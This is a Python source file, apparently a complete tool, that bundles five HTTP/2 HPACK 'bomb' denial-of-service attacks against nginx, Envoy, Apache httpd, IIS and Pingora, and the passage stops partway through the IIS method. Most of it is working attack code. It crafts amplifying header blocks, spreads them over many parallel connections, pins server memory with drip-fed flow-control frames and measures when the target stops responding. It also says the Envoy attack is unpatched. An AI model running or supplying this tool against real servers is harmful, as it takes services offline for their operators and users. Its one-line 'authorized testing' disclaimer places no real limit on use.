#!/usr/bin/env python3
"""
http2bomb.py - HTTP/2 Bomb
Unified HPACK Bomb + Window Stall Testing Framework
Created by: Destiny Creates
==========================================================================
Consolidates all five PoC methods from the MADBugs HTTP/2 Bomb research (2026).

Methods:
  nginx    - Tiny 'a:' header indexed reference bomb        (~70:1 amplification)
  envoy    - Fat 4 KB cookie crumb indexed reference bomb (~5,700:1 amplification)
  httpd    - Empty cookie crumb quadratic-merge bomb      (~4,000:1 amplification)
  iis      - Tiny 'a:' header bomb, 900-header IIS limit    (~68:1 amplification)
  pingora  - Tiny 'a:' header bomb, h2c or TLS              (~62:1 amplification)
  all      - Run all five methods sequentially

Usage:
  python3 http2bomb.py <URL_or_IP[:port]> [options]

Examples:
  python3 http2bomb.py https://target.com
  python3 http2bomb.py https://target.com --method all
  python3 http2bomb.py 10.0.0.1:443 --method nginx -n 5 --streams 64
  python3 http2bomb.py 10.0.0.2:443 --method envoy --refs 8192 --cookie-size 4058
  python3 http2bomb.py 10.0.0.3:443 --method httpd --refs 4091
  python3 http2bomb.py 10.0.0.4:443 --method iis --verify
  python3 http2bomb.py http://10.0.0.5:80 --method pingora --h2c

FOR AUTHORIZED SECURITY TESTING ON SYSTEMS YOU OWN ONLY.
"""

import argparse
import socket
import ssl
import struct
import sys
import threading
import time
import urllib.parse
import urllib.request
from typing import List, Optional, Tuple

# ─────────────────────────────────────────────────────────────────────────────
# Terminal Colors
# ─────────────────────────────────────────────────────────────────────────────

class C:
    RED     = "\033[91m"
    GREEN   = "\033[92m"
    YELLOW  = "\033[93m"
    BLUE    = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN    = "\033[96m"
    BOLD    = "\033[1m"
    DIM     = "\033[2m"
    RESET   = "\033[0m"

def banner():
    print(f"""{C.CYAN}{C.BOLD}
╔══════════════════════════════════════════════════════════════════════════╗
║              HTTP/2 Bomb  -  HPACK Memory Exhaustion Framework           ║
║              Created by Destiny Creates  |  MADBugs Research (2026)      ║
╠══════════════════════════════════════════════════════════════════════════╣
║  [1] nginx    tiny 'a:' header indexed ref bomb     ~70:1 amplification ║
║  [2] envoy    fat 4 KB cookie crumb bomb         ~5,700:1 amplification ║
║  [3] httpd    empty cookie crumb quadratic bomb  ~4,000:1 amplification ║
║  [4] iis      tiny 'a:' header, 900-hdr limit       ~68:1 amplification ║
║  [5] pingora  tiny 'a:' header, h2c or TLS           ~62:1 amplification ║
║  [6] all      run all five methods sequentially                          ║
╠══════════════════════════════════════════════════════════════════════════╣
║  FOR AUTHORIZED SECURITY TESTING ON SYSTEMS YOU OWN ONLY                ║
╚══════════════════════════════════════════════════════════════════════════╝
{C.RESET}""")

def err(msg):   print(f"{C.RED}[x]{C.RESET} {msg}", flush=True)
def ok(msg):    print(f"{C.GREEN}[+]{C.RESET} {msg}", flush=True)
def info(msg):  print(f"{C.CYAN}[*]{C.RESET} {msg}", flush=True)
def warn(msg):  print(f"{C.YELLOW}[!]{C.RESET} {msg}", flush=True)
def step(msg):  print(f"{C.BLUE}[>]{C.RESET} {C.BOLD}{msg}{C.RESET}", flush=True)

# ─────────────────────────────────────────────────────────────────────────────
# HTTP/2 Constants
# ─────────────────────────────────────────────────────────────────────────────

H2_PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"

FRAME_DATA          = 0x0
FRAME_HEADERS       = 0x1
FRAME_RST_STREAM    = 0x3
FRAME_SETTINGS      = 0x4
FRAME_PING          = 0x6
FRAME_GOAWAY        = 0x7
FRAME_WINDOW_UPDATE = 0x8
FRAME_CONTINUATION  = 0x9

FLAG_END_STREAM  = 0x1
FLAG_END_HEADERS = 0x4
FLAG_ACK         = 0x1

SETTINGS_ENABLE_PUSH         = 0x2
SETTINGS_INITIAL_WINDOW_SIZE = 0x4

MAX_FRAME_SIZE = 16384

# ─────────────────────────────────────────────────────────────────────────────
# Low-level Frame / HPACK Helpers
# ─────────────────────────────────────────────────────────────────────────────

def h2_frame(ftype: int, flags: int, stream_id: int, payload: bytes) -> bytes:
    return (
        struct.pack("!I", len(payload))[1:]
        + struct.pack("!BB", ftype, flags)
        + struct.pack("!I", stream_id & 0x7FFFFFFF)
        + payload
    )

def settings_frame(params: list, ack: bool = False) -> bytes:
    if ack:
        return h2_frame(FRAME_SETTINGS, FLAG_ACK, 0, b"")
    payload = b"".join(struct.pack("!HI", pid, val) for pid, val in params)
    return h2_frame(FRAME_SETTINGS, 0, 0, payload)

def window_update_frame(stream_id: int, increment: int) -> bytes:
    return h2_frame(FRAME_WINDOW_UPDATE, 0, stream_id,
                    struct.pack("!I", increment & 0x7FFFFFFF))

def ping_ack_frame(opaque: bytes) -> bytes:
    return h2_frame(FRAME_PING, FLAG_ACK, 0, opaque)

def hpack_int(value: int, prefix_bits: int, first_byte_prefix: int) -> bytes:
    max_prefix = (1 << prefix_bits) - 1
    if value < max_prefix:
        return bytes([first_byte_prefix | value])
    out = bytearray([first_byte_prefix | max_prefix])
    value -= max_prefix
    while value >= 128:
        out.append((value & 0x7F) | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)

def hpack_string(data: bytes) -> bytes:
    return hpack_int(len(data), 7, 0x00) + data

def indexed(index: int) -> bytes:
    return hpack_int(index, 7, 0x80)

def literal_with_indexing(name_index: int, value: bytes) -> bytes:
    return hpack_int(name_index, 6, 0x40) + hpack_string(value)

def literal_without_indexing(name_index: int, value: bytes) -> bytes:
    return hpack_int(name_index, 4, 0x00) + hpack_string(value)

def parse_frames(data: bytes) -> List[Tuple[int, int, int, bytes]]:
    out = []
    off = 0
    while len(data) - off >= 9:
        length = (data[off] << 16) | (data[off + 1] << 8) | data[off + 2]
        if len(data) - off < 9 + length:
            break
        ftype   = data[off + 3]
        flags   = data[off + 4]
        sid     = struct.unpack("!I", data[off + 5:off + 9])[0] & 0x7FFFFFFF
        payload = data[off + 9:off + 9 + length]
        out.append((ftype, flags, sid, payload))
        off += 9 + length
    return out

def split_into_frames(stream_id: int, header_block: bytes) -> List[bytes]:
    frames = []
    off    = 0
    first  = True
    while off < len(header_block):
        chunk   = header_block[off:off + MAX_FRAME_SIZE]
        off    += len(chunk)
        is_last = off >= len(header_block)
        if first:
            flags = FLAG_END_STREAM | (FLAG_END_HEADERS if is_last else 0)
            frames.append(h2_frame(FRAME_HEADERS, flags, stream_id, chunk))
            first = False
        else:
            flags = FLAG_END_HEADERS if is_last else 0
            frames.append(h2_frame(FRAME_CONTINUATION, flags, stream_id, chunk))
    return frames

# ─────────────────────────────────────────────────────────────────────────────
# HPACK Bomb Builders
# ─────────────────────────────────────────────────────────────────────────────

def build_tiny_header_bomb(num_headers: int, scheme_https: bool = False,
                            authority: str = "x") -> bytes:
    """
    Tiny indexed-reference bomb - shared shape for nginx / pingora / iis.

    Wire cost:    ~1 byte per header reference (0xbe)
    Server cost:  ~59 B (nginx/pingora) or ~68 B (IIS) per decoded header
                  from per-entry bookkeeping, not value size.

    Steps:
      1. Emit pseudo-headers via static table (indexed refs - 1 byte each).
      2. Add (':authority', authority) to dynamic table via literal+indexing.
      3. Add ('a', '') to dynamic table -> becomes dynamic entry 62.
      4. Emit (num_headers-5) x 0xbe (indexed ref to entry 62).

    scheme_https=True  -> uses static index 7 (:scheme: https) - required for IIS.
    scheme_https=False -> uses static index 6 (:scheme: http)  - nginx / pingora.
    """
    block = bytearray()
    block.append(0x80 | 2)
    block.append(0x80 | 4)
    block.append(0x80 | (7 if scheme_https else 6))
    block.append(0x41)
    block.extend(hpack_string(authority.encode()))
    block.append(0x40)
    block.extend(hpack_string(b"a"))
    block.extend(hpack_string(b""))
    block.extend(b"\xbe" * max(0, num_headers - 5))
    return bytes(block)


def build_envoy_cookie_bomb(authority: str, cookie_value_size: int,
                             refs: int) -> bytes:
    """
    Fat cookie crumb bomb for Envoy (~5,700:1).

    Inserts one large cookie (<= 4058 B to fit the 4096-byte HPACK dynamic table)
    as dyn[62], then emits `refs` indexed references.
    Envoy appends each crumb into a growing buffer -> wire->cookie amplification.

    Static table:
      idx 2  = :method GET
      idx 7  = :scheme https
      idx 4  = :path /
      idx 1  = :authority (name only)
      idx 32 = cookie (name only)
    """
    if cookie_value_size > 4058:
        cookie_value_size = 4058
    cookie_value = b"x" * cookie_value_size
    block = bytearray()
    block += indexed(2)
    block += indexed(7)
    block += indexed(4)
    block += literal_without_indexing(1, authority.encode())
    block += literal_with_indexing(32, cookie_value)
    block += indexed(62) * refs
    return bytes(block)


def build_httpd_cookie_bomb(authority: str, path: str, refs: int) -> bytes:
    """
    Empty cookie crumb bomb for Apache httpd (~4,000:1).

    An empty cookie crumb (38-byte dynamic table entry) is referenced thousands
    of times. httpd rebuilds the merged cookie string on every crumb, leaving
    each older allocation live -> quadratic memory growth even from empty cookie values.
    Fixed in mod_http2 v2.0.41 (CVE-2026-49975).

    Static table:
      idx 32 = cookie (name only)
      idx 4  = :path (name only, used here with literal value)
    """
    block = bytearray()
    block += indexed(2)
    block += indexed(7)
    block += literal_without_indexing(4, path.encode())
    block += literal_without_indexing(1, authority.encode())
    block += literal_with_indexing(32, b"")
    block += indexed(62) * refs
    return bytes(block)

# ─────────────────────────────────────────────────────────────────────────────
# HTTP/2 Connection
# ─────────────────────────────────────────────────────────────────────────────

class H2Connection:
    """Manages a single TLS+H2 (or h2c) connection with bomb sending and drip hold."""

    def __init__(self, host: str, port: int, tls: bool, server_name: str,
                 conn_id: int = 0, verbose: bool = False):
        self.host        = host
        self.port        = port
        self.tls         = tls
        self.server_name = server_name
        self.conn_id     = conn_id
        self.verbose     = verbose
        self.sock        = None
        self.stream_ids: List[int] = []
        self.active  = False
        self.resets  = 0
        self.goaways = 0

    def _log(self, msg: str):
        if self.verbose:
            print(f"  {C.DIM}[conn {self.conn_id}]{C.RESET} {msg}", flush=True)

    def connect(self, timeout: float = 15.0):
        raw = socket.create_connection((self.host, self.port), timeout=timeout)
        raw.settimeout(timeout)
        if self.tls:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode    = ssl.CERT_NONE
            ctx.set_alpn_protocols(["h2"])
            self.sock = ctx.wrap_socket(raw, server_hostname=self.server_name)
            proto = self.sock.selected_alpn_protocol()
            if proto != "h2":
                self.sock.close()
                raise RuntimeError(f"ALPN returned {proto!r}, expected 'h2'")
        else:
            self.sock = raw
        self._log("connected")

    def handshake(self, initial_window: int = 0):
        """
        Send H2 client preface + SETTINGS.
        Setting INITIAL_WINDOW_SIZE=0 stalls server responses immediately,
        pinning all allocated memory until drip-fed WINDOW_UPDATEs reset the timeout.
        """
        self.sock.sendall(H2_PREFACE)
        self.sock.sendall(settings_frame([
            (SETTINGS_ENABLE_PUSH,         0),
            (SETTINGS_INITIAL_WINDOW_SIZE, initial_window),
        ]))
        self._drain(timeout=2.0)
        self.sock.sendall(settings_frame([], ack=True))
        self.active = True
        self._log(f"handshake OK (INITIAL_WINDOW_SIZE={initial_window})")

    def send_hpack_block(self, hpack_block: bytes, num_streams: int) -> int:
        total = 0
        for i in range(num_streams):
            sid = 2 * i + 1
            self.stream_ids.append(sid)
            for f in split_into_frames(sid, hpack_block):
                self.sock.sendall(f)
                total += len(f)
        self._drain(timeout=1.0)
        return total

    def hold_with_drip(self, hold_seconds: float, drip_interval: float = 50.0,
                        drip_bytes: int = 1):
        """
        Keep server memory pinned by drip-feeding WINDOW_UPDATE frames.

        Each WINDOW_UPDATE lets the server send `drip_bytes` of response body,
        which resets the server's send-timeout timer. The stream stays alive
        indefinitely as long as there are body bytes outstanding - and because
        INITIAL_WINDOW_SIZE was set to 0, the server can never finish sending.
        """
        t0    = time.monotonic()
        drips = 0
        while time.monotonic() - t0 < hold_seconds and self.active:
            wait_until = min(time.monotonic() + drip_interval, t0 + hold_seconds)
            while time.monotonic() < wait_until and self.active:
                self._drain(timeout=min(5.0, wait_until - time.monotonic()))
            if not self.active:
                break
            try:
                self.sock.sendall(window_update_frame(0, drip_bytes))
                for sid in self.stream_ids:
                    self.sock.sendall(window_update_frame(sid, drip_bytes))
                drips += 1
                self._log(f"drip #{drips} - {len(self.stream_ids)} streams")
            except OSError:
                self.active = False
                break

    def _drain(self, timeout: float = 1.0):
        self.sock.settimeout(timeout)
        try:
            while True:
                data = self.sock.recv(65536)
                if not data:
                    self.active = False
                    return
                for ftype, flags, sid, payload in parse_frames(data):
                    if ftype == FRAME_PING and not (flags & FLAG_ACK):
                        try:
                            self.sock.sendall(ping_ack_frame(payload))
                        except OSError:
                            self.active = False
                            return
                    elif ftype == FRAME_GOAWAY:
                        self.goaways += 1
                        self.active = False
                        self._log("GOAWAY received - connection terminated by server")
                        return
                    elif ftype == FRAME_RST_STREAM:
                        self.resets += 1
                    elif ftype == FRAME_SETTINGS and not (flags & FLAG_ACK):
                        try:
                            self.sock.sendall(settings_frame([], ack=True))
                        except OSError:
                            pass
        except (socket.timeout, ssl.SSLWantReadError, BlockingIOError):
            pass
        except OSError:
            self.active = False

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

# ─────────────────────────────────────────────────────────────────────────────
# Multi-connection Attack Orchestrator (shared by all five methods)
# ─────────────────────────────────────────────────────────────────────────────

def run_attack(
    host: str, port: int, tls: bool, server_name: str,
    hpack_block: bytes,
    num_connections: int, num_streams: int,
    hold_seconds: float, drip_interval: float, drip_bytes: int,
    verbose: bool, label: str,
) -> dict:
    """
    Three-phase attack:
      Phase 1a - Establish all connections in parallel.
      Phase 1b - Send HPACK bombs on all connections in parallel.
      Phase 2  - Hold server memory with drip-fed WINDOW_UPDATEs.
    """
    connections: List[H2Connection] = []
    total_wire = 0
    lock = threading.Lock()
    t_start = time.monotonic()

    # Phase 1a: Connect
    step(f"Phase 1a - Establishing {num_connections} H2 connection(s) to "
         f"{'https' if tls else 'h2c'}://{host}:{port} ...")

    def connect_worker(i: int):
        c = H2Connection(host, port, tls, server_name, conn_id=i, verbose=verbose)
        try:
            c.connect()
            c.handshake(initial_window=0)
            with lock:
                connections.append(c)
        except Exception as exc:
            if verbose:
                err(f"Connection {i} failed: {exc}")
            c.close()

    conn_threads = []
    for i in range(num_connections):
        t = threading.Thread(target=connect_worker, args=(i,), daemon=True)
        t.start()
        conn_threads.append(t)
        time.sleep(0.02)
    for t in conn_threads:
        t.join(timeout=30)

    n_conn = len(connections)
    if n_conn == 0:
        err("No connections established - is the target reachable and HTTP/2 enabled?")
        return {"connections": 0, "wire_bytes": 0, "duration": time.monotonic() - t_start,
                "active": 0, "resets": 0, "goaways": 0}
    ok(f"{n_conn}/{num_connections} connections established "
       f"in {time.monotonic() - t_start:.1f}s")

    # Phase 1b: Send bombs
    step(f"Phase 1b - Sending [{label}] HPACK bomb(s) on {n_conn} connection(s)...")

    def bomb_worker(c: H2Connection):
        nonlocal total_wire
        try:
            wire = c.send_hpack_block(hpack_block, num_streams)
            with lock:
                total_wire += wire
            if verbose:
                ok(f"Conn {c.conn_id}: {wire/1024:.1f} KB sent "
                   f"({num_streams} streams x {len(hpack_block)} B/stream)")
        except Exception as exc:
            if verbose:
                err(f"Conn {c.conn_id} send failed: {exc}")
            c.active = False

    bomb_threads = []
    t_bomb = time.monotonic()
    for c in connections:
        t = threading.Thread(target=bomb_worker, args=(c,), daemon=True)
        t.start()
        bomb_threads.append(t)
    for t in bomb_threads:
        t.join(timeout=120)

    t_sent = time.monotonic() - t_bomb
    rate   = total_wire / max(t_sent, 0.001) / 1024 / 1024
    ok(f"Bombs delivered - {total_wire/1024/1024:.2f} MB in {t_sent:.1f}s "
       f"({rate:.1f} MB/s)")

    # Phase 2: Hold
    if hold_seconds > 0:
        step(f"Phase 2 - Holding server memory for {hold_seconds:.0f}s "
             f"(drip every {drip_interval:.0f}s, {drip_bytes} B/drip)...")
        hold_threads = []
        for c in connections:
            t = threading.Thread(
                target=c.hold_with_drip,
                args=(hold_seconds, drip_interval, drip_bytes),
                daemon=True,
            )
            t.start()
            hold_threads.append(t)
        try:
            for t in hold_threads:
                t.join()
        except KeyboardInterrupt:
            warn("Hold phase interrupted by user.")

    t_total   = time.monotonic() - t_start
    n_active  = sum(1 for c in connections if c.active)
    n_resets  = sum(c.resets  for c in connections)
    n_goaways = sum(c.goaways for c in connections)
    for c in connections:
        c.close()

    return {
        "connections": n_conn,
        "wire_bytes":  total_wire,
        "duration":    t_total,
        "active":      n_active,
        "resets":      n_resets,
        "goaways":     n_goaways,
    }

# ─────────────────────────────────────────────────────────────────────────────
# Pre-flight: H2 Connectivity Check
# ─────────────────────────────────────────────────────────────────────────────

def probe_h2(host: str, port: int, tls: bool, server_name: str,
             timeout: float = 5.0) -> Tuple[bool, str]:
    """
    Attempt a minimal H2 handshake to verify the target speaks HTTP/2.
    Returns (success, detail_string).
    """
    try:
        raw = socket.create_connection((host, port), timeout=timeout)
        if tls:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode    = ssl.CERT_NONE
            ctx.set_alpn_protocols(["h2"])
            sock   = ctx.wrap_socket(raw, server_hostname=server_name)
            proto  = sock.selected_alpn_protocol()
            cipher = sock.cipher()
            tls_v  = sock.version()
            if proto != "h2":
                sock.close()
                return False, (f"ALPN returned {proto!r} - server likely does not support HTTP/2. "
                               f"Try --h2c if the server uses cleartext h2.")
            sock.sendall(H2_PREFACE)
            sock.sendall(settings_frame([(SETTINGS_ENABLE_PUSH, 0)]))
            sock.settimeout(2.0)
            try:
                data   = sock.recv(65536)
                frames = parse_frames(data)
                has_settings = any(ft == FRAME_SETTINGS for ft, *_ in frames)
                sock.close()
                detail = (f"HTTP/2 via ALPN | {tls_v} | "
                          f"Cipher: {cipher[0] if cipher else 'unknown'} | "
                          f"Server SETTINGS: {'yes' if has_settings else 'not yet'}")
                return True, detail
            except socket.timeout:
                sock.close()
                return True, f"HTTP/2 via ALPN (no immediate data) | {tls_v}"
        else:
            raw.sendall(H2_PREFACE)
            raw.sendall(settings_frame([(SETTINGS_ENABLE_PUSH, 0)]))
            raw.settimeout(2.0)
            try:
                data   = raw.recv(65536)
                frames = parse_frames(data)
                raw.close()
                if any(ft == FRAME_SETTINGS for ft, *_ in frames):
                    return True, "HTTP/2 cleartext (h2c) confirmed - server sent SETTINGS"
                return False, "Got data but no SETTINGS - server may not support h2c"
            except socket.timeout:
                raw.close()
                return True, "h2c likely (no immediate preface from server)"
    except ConnectionRefusedError:
        return False, "Connection refused - port may be closed or firewall blocking"
    except socket.timeout:
        return False, "Connection timed out"
    except ssl.SSLError as e:
        return False, f"TLS error: {e}"
    except Exception as e:
        return False, str(e)

# ─────────────────────────────────────────────────────────────────────────────
# Accessibility Probe (used by IIS method, optional for others)
# ─────────────────────────────────────────────────────────────────────────────

def start_accessibility_probe(host: str, port: int, tls: bool,
                               results: list, stop_event: threading.Event,
                               interval: float = 5.0) -> threading.Thread:
    def _probe():
        scheme = "https" if tls else "http"
        url    = f"{scheme}://{host}:{port}/"
        ctx    = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode    = ssl.CERT_NONE
        t0 = time.monotonic()
        while not stop_event.is_set():
            elapsed = time.monotonic() - t0
            try:
                start = time.monotonic()
                resp  = urllib.request.urlopen(
                    urllib.request.Request(url), timeout=4, context=ctx)
                latency = (time.monotonic() - start) * 1000
                results.append((elapsed, resp.status, latency))
            except Exception:
                results.append((elapsed, 0, 5000.0))
            stop_event.wait(interval)

    t = threading.Thread(target=_probe, daemon=True)
    t.start()
    return t

def print_probe_results(results: list):
    if not results:
        return
    print(f"\n  {C.BOLD}Accessibility Probe ({len(results)} samples){C.RESET}")
    accessible = sum(1 for _, s, _ in results if s > 0)
    denied     = len(results) - accessible
    print(f"    {C.GREEN}Accessible: {accessible}/{len(results)}{C.RESET}  "
          f"{C.RED}Denied/Timeout: {denied}/{len(results)}{C.RESET}")
    first_deny = next((t for t, s, _ in results if s == 0), None)
    last_deny  = max((t for t, s, _ in results if s == 0), default=None)
    if first_deny is not None:
        window = (last_deny - first_deny) if last_deny != first_deny else 0
        print(f"    First denial at t+{first_deny:.0f}s  "
              f"Last denial at t+{last_deny:.0f}s  "
              f"Window: ~{window:.0f}s")
    print(f"\n  {'Elapsed':>10}  {'Status':>6}  {'Latency':>9}  Chart")
    for elapsed, status, latency in results:
        if status > 0:
            bar   = C.GREEN + "#" * min(40, int(latency / 50)) + C.RESET
            label = f"{C.GREEN}{status}{C.RESET}"
        else:
            bar   = C.RED + "X DENIED/TIMEOUT" + C.RESET
            label = f"{C.RED}ERR{C.RESET}"
        print(f"  t+{elapsed:7.0f}s  {label:>6}  {latency:7.0f} ms  {bar}")

# ─────────────────────────────────────────────────────────────────────────────
# IIS: Verify mode - test ENHANCE_YOUR_CALM threshold
# ─────────────────────────────────────────────────────────────────────────────

def iis_verify(host: str, port: int, server_name: str):
    """
    Probe IIS with increasing header counts to locate the ENHANCE_YOUR_CALM
    cutoff (typically at ~910 headers). Useful to confirm IIS is the target
    and to tune --headers below the blocking threshold.
    """
    info(f"IIS Verify Mode - probing {host}:{port} for ENHANCE_YOUR_CALM threshold")
    print(f"\n  {'Headers':>8}  {'Wire':>8}  {'Result':<40}")
    print(f"  {'─'*8}  {'─'*8}  {'─'*40}")

    for count in [10, 100, 500, 900, 910, 1000, 5000]:
        hpack = build_tiny_header_bomb(count, scheme_https=True, authority=server_name)
        result = "no response"
        try:
            c = H2Connection(host, port, tls=True, server_name=server_name)
            c.connect(timeout=10)
            c.sock.sendall(H2_PREFACE)
            c.sock.sendall(settings_frame([(SETTINGS_ENABLE_PUSH, 0)]))
            c._drain(timeout=2.0)
            c.sock.sendall(settings_frame([], ack=True))

            for f in split_into_frames(1, hpack):
                c.sock.sendall(f)

            time.sleep(0.5)
            c.sock.settimeout(2)
            try:
                while True:
                    data = c.sock.recv(65536)
                    if not data:
                        break
                    for ftype, flags, sid, payload in parse_frames(data):
                        if ftype == FRAME_RST_STREAM and sid == 1:
                            code  = struct.unpack("!I", payload[:4])[0] if len(payload) >= 4 else 0
                            names = {0: "NO_ERROR", 1: "PROTOCOL_ERROR", 0xb: "ENHANCE_YOUR_CALM"}
                            result = f"RST_STREAM 0x{code:x} ({names.get(code, 'UNKNOWN')})"
                        elif ftype == FRAME_HEADERS and sid == 1:
                            result = "ACCEPTED - HEADERS response received"
                        elif ftype == FRAME_GOAWAY:
                            result = "GOAWAY"
            except (socket.timeout, ssl.SSLWantReadError):
                if result == "no response":
                    result = "no RST/HEADERS within timeout"
            c.close()
        except Exception as e:
            result = f"ERROR: {e}"

        if "ACCEPTED" in result:
            colour, marker = C.GREEN, "OK      "
        elif "ENHANCE" in result:
            colour, marker = C.RED,   "BLOCKED "
        elif "ERROR" in result:
            colour, marker = C.YELLOW,"ERROR   "
        else:
            colour, marker = C.YELLOW,"UNKNOWN "

        print(f"  {count:>8}  {len(hpack):>7}B  "
              f"{colour}{marker}{C.RESET}  {result}")

    print(f"\n  Expected: <=900  -> ACCEPTED")
    print(f"           >=1000 -> ENHANCE_YOUR_CALM (RST_STREAM 0xb)")
    print(f"  All PROTOCOL_ERROR -> encoding mismatch (check :scheme uses index 7 for HTTPS)\n")

# ─────────────────────────────────────────────────────────────────────────────
# Result Printer
# ─────────────────────────────────────────────────────────────────────────────

def print_method_header(label: str, host: str, port: int, tls: bool,
                        amp: str, params: dict):
    scheme = "https" if tls else "http"
    print(f"\n{C.BOLD}{C.MAGENTA}{'='*72}{C.RESET}")
    print(f"{C.BOLD}{C.MAGENTA}  Method      : {label}{C.RESET}")
    print(f"{C.BOLD}{C.MAGENTA}  Target      : {scheme}://{host}:{port}{C.RESET}")
    print(f"{C.BOLD}{C.MAGENTA}  Amplification: ~{amp}{C.RESET}")
    for k, v in params.items():
        print(f"  {k:<22}: {v}")
    print(f"{C.BOLD}{C.MAGENTA}{'='*72}{C.RESET}\n")

def print_results(stats: dict, est_server_mem: int = 0, amp_ratio: float = 0.0):
    print(f"\n{C.BOLD}{'─'*72}{C.RESET}")
    print(f"{C.BOLD}  Attack Summary{C.RESET}")
    print(f"{'─'*72}")
    print(f"  Total duration    : {stats['duration']:.1f}s")
    print(f"  Connections used  : {stats['connections']} "
          f"({stats['active']} still active at end)")
    print(f"  Wire uploaded     : {stats['wire_bytes']/1024/1024:.3f} MB")
    if est_server_mem > 0:
        print(f"  Est. server mem   : {est_server_mem/1024/1024:.0f} MB "
              f"({est_server_mem/1024/1024/1024:.2f} GB)")
        print(f"  Actual amp ratio  : {amp_ratio:.0f}:1")
    print(f"  RST frames rcvd   : {stats['resets']}")
    print(f"  GOAWAY frames rcvd: {stats['goaways']}")
    print(f"{'─'*72}\n")

# ─────────────────────────────────────────────────────────────────────────────
# Method: nginx
# ─────────────────────────────────────────────────────────────────────────────

def method_nginx(args, host: str, port: int, tls: bool, server_name: str):
    """
    nginx HPACK bomb - tiny 'a:' header, ~70:1 amplification.

    Each 0xbe wire byte -> server allocates:
      3  B  in state.pool  (name copy + value copy)
      56 B  in r->pool     (ngx_table_elt_t via ngx_list_push)
    ~59 B x 1.17 pool-block overhead ~69 B/wire-byte.
    Fixed in nginx 1.29.8 via max_headers directive.
    """
    n_conn    = args.connections
    n_streams = args.streams
    n_headers = min(args.headers, 32000)
    hold      = args.hold
    drip_int  = args.drip_interval

    mem_per_stream = n_headers * 59 * 1.17
    mem_total      = n_conn * n_streams * mem_per_stream

    print_method_header(
        "nginx - Tiny 'a:' header indexed reference bomb", host, port, tls, "~70:1",
        {
            "Connections"     : n_conn,
            "Streams/conn"    : n_streams,
            "Headers/stream"  : f"{n_headers:,}  (nginx cap: 32,768)",
            "Hold"            : f"{hold}s",
            "Drip interval"   : f"{drip_int}s",
            "Est. server mem" : f"{mem_total/1024/1024:.0f} MB "
                                f"({mem_total/1024/1024/1024:.2f} GB)",
        }
    )

    hpack = build_tiny_header_bomb(n_headers, scheme_https=False)
    stats = run_attack(host, port, tls, server_name, hpack,
                       n_conn, n_streams, hold, drip_int, 1,
                       args.verbose, "nginx")
    amp = mem_total / max(stats["wire_bytes"], 1)
    print_results(stats, int(mem_total), amp)

# ─────────────────────────────────────────────────────────────────────────────
# Method: envoy
# ─────────────────────────────────────────────────────────────────────────────

def method_envoy(args, host: str, port: int, tls: bool, server_name: str):
    """
    Envoy HPACK cookie crumb bomb - fat 4 KB cookie, ~5,700:1 amplification.

    Envoy appends each cookie crumb into a growing buffer.
    One 4 KB cookie + 8192 indexed references = a ~32 MB logical cookie per stream.
    Fix status: unpatched as of May 2026.
    """
    n_conn      = args.connections
    n_streams   = args.streams
    refs        = args.refs
    cookie_size = min(args.cookie_size, 4058)
    hold        = args.hold
    drip_int    = args.drip_interval

    crumbs         = refs + 1
    coalesced_B    = crumbs * cookie_size + (crumbs - 1) * 2
    mem_per_stream = coalesced_B
    mem_total      = n_conn * n_streams * mem_per_stream

    hpack = build_envoy_cookie_bomb(server_name, cookie_size, refs)
    wire_to_cookie = coalesced_B / max(len(hpack), 1)

    print_method_header(
        "envoy - Fat 4 KB cookie crumb indexed reference bomb", host, port, tls, "~5,700:1",
        {
            "Connections"          : n_conn,
            "Streams/conn"         : n_streams,
            "Cookie value size"    : f"{cookie_size} B",
            "Refs/stream"          : f"{refs:,}",
            "HPACK block size"     : f"{len(hpack)} B",
            "Est. final cookie"    : f"{coalesced_B/1024/1024:.1f} MB per stream",
            "Wire->cookie ratio"   : f"{wire_to_cookie:.0f}:1",
            "Hold"                 : f"{hold}s",
            "Drip interval"        : f"{drip_int}s",
            "Est. total server mem": f"{mem_total/1024/1024:.0f} MB "
                                     f"({mem_total/1024/1024/1024:.2f} GB)",
        }
    )

    stats = run_attack(host, port, tls, server_name, hpack,
                       n_conn, n_streams, hold, drip_int, 1,
                       args.verbose, "envoy")
    amp = mem_total / max(stats["wire_bytes"], 1)
    print_results(stats, int(mem_total), amp)

# ─────────────────────────────────────────────────────────────────────────────
# Method: httpd
# ─────────────────────────────────────────────────────────────────────────────

def method_httpd(args, host: str, port: int, tls: bool, server_name: str):
    """
    Apache httpd HPACK cookie crumb bomb - empty cookie, ~4,000:1 amplification.

    httpd rebuilds the merged cookie string on every crumb, leaving each
    older copy live -> quadratic memory growth even from empty cookie values.
    Fixed in mod_http2 v2.0.41 (CVE-2026-49975).
    """
    n_conn    = args.connections
    n_streams = args.streams
    refs      = args.refs
    path      = args.path
    hold      = args.hold
    drip_int  = args.drip_interval

    accepted_refs  = min(refs, 4091)
    merge_alloc    = accepted_refs * (accepted_refs + 1) + accepted_refs
    mem_per_stream = merge_alloc
    mem_total      = n_conn * n_streams * mem_per_stream

    hpack = build_httpd_cookie_bomb(server_name, path, refs)

    print_method_header(
        "httpd - Empty cookie crumb quadratic-merge bomb", host, port, tls, "~4,000:1",
        {
            "Connections"          : n_conn,
            "Streams/conn"         : n_streams,
            "Refs/stream"          : f"{refs:,}  (effective cap: 4,091)",
            "Request path"         : path,
            "HPACK block size"     : f"{len(hpack)} B",
            "Est. merge alloc"     : f"{merge_alloc/1024/1024:.2f} MB per stream",
            "Wire->alloc ratio"    : f"{merge_alloc/max(len(hpack),1):.0f}:1",
            "Hold"                 : f"{hold}s",
            "Drip interval"        : f"{drip_int}s",
            "Est. total server mem": f"{mem_total/1024/1024:.0f} MB "
                                     f"({mem_total/1024/1024/1024:.2f} GB)",
        }
    )

    stats = run_attack(host, port, tls, server_name, hpack,
                       n_conn, n_streams, hold, drip_int, 1,
                       args.verbose, "httpd")
    amp = mem_total / max(stats["wire_bytes"], 1)
    print_results(stats, int(mem_total), amp)

# ─────────────────────────────────────────────────────────────────────────────
# Method: iis
# ─────────────────────────────────────────────────────────────────────────────

def method_iis(args, host: str, port: int, tls: bool, server_name: str):
    """
